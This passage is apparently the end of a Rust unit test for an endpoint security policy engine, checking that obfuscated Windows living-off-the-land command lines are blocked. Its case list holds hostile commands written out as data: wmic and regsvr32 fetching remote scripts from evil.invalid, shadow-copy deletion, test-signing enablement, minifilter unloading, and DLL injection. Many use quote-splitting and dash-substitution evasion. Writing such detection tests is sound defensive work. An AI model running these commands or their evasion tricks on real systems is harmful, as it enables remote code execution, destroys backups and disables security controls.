                name: "LOLBin Obfuscation Test".to_owned(),
                description: None,
                revision: 1,
                precedence_model: PrecedenceModel::DenyWins,
                precedence_options: Default::default(),
                mode: Mode::Enforce,
                mode_options: Default::default(),
                settings: PolicySettings::default(),
                unknown: Default::default(),
                governance: Default::default(),
                perf: Default::default(),
                exclusions: Default::default(),
                rule_sets: vec![rs.id],
                scope: None,
                rule_set_scopes: Vec::new(),
                location_profiles: Vec::new(),
                confirm_permit_all: None,
                metadata: Metadata::default(),
            },
            rule_sets: vec![rs],
        }
        .validate()
        .expect("valid policy");
        let eval = Evaluator::new(&doc).expect("compiles");
        let vars = PathVariables::new();

        let cases: &[(&str, &str)] = &[
            (
                r"C:\Windows\System32\wbem\wmic.exe",
                "wmic.exe   process\t  call   create calc.exe",
            ),
            (
                r"C:\Windows\System32\wbem\wmic.exe",
                r#"wmic.exe "process" "call" "create" calc.exe"#,
            ),
            (
                r"C:\Windows\System32\wbem\wmic.exe",
                "wmic.exe os get /format:\"http://evil.invalid/x.xsl\"",
            ),
            (
                r"C:\Windows\System32\wbem\wmic.exe",
                "wmic.exe os get \u{2013}format:https://evil.invalid/x.xsl",
            ),
            (
                r"C:\Windows\System32\regsvr32.exe",
                r#"regsvr32.exe /s /u /i:"http://evil.invalid/a.sct" foo.dll"#,
            ),
            (
                r"C:\Windows\System32\regsvr32.exe",
                "regsvr32.exe /s /u \u{2013}i:http://evil.invalid/a.sct foo.dll",
            ),
            (
                r"C:\Windows\System32\regsvr32.exe",
                r#"regsvr32.exe /s /u "scrobj"."dll""#,
            ),
            (
                r"C:\Windows\System32\rundll32.exe",
                r#"rundll32.exe "url.dll,File""ProtocolHandler" calc.exe"#,
            ),
            (
                r"C:\Windows\System32\vssadmin.exe",
                "vssadmin.exe delete\t  shadows /all /quiet",
            ),
            (
                r"C:\Windows\System32\vssadmin.exe",
                r#"vssadmin.exe "delete" "shadows" /all"#,
            ),
            (
                r"C:\Windows\System32\bcdedit.exe",
                r#"bcdedit.exe /set "test""signing" on"#,
            ),
            (
                r"C:\Windows\System32\fltmc.exe",
                r#"fltmc.exe "un""load" minifilter"#,
            ),
            (
                r"C:\Windows\System32\mavinject.exe",
                r#"mavinject.exe 1234 /"inject""running" evil.dll"#,
            ),
            (
                r"C:\Windows\System32\odbcconf.exe",
                r#"odbcconf.exe /a "{reg""svr evil.dll}""#,
            ),
        ];

        for &(path, cmd) in cases {
            let facts = ObjectFacts::new().with_path(PathFact::new(path, &VolumeMap::default()));
            let mut ctx = EvaluationContext::new();
            ctx.process = ProcessContext::with_command_line(cmd);
            let d = eval.evaluate(
                &Subject {
                    object_type: ObjectType::Executable,
                    facts: &facts,
                    variables: &vars,
                    context: &ctx,
                },
                crate::decision::TraceId([0; 16]),
            );
            assert!(d.outcome().stops(), "expected block for `{cmd}` -> {d:?}");
        }
    }
}
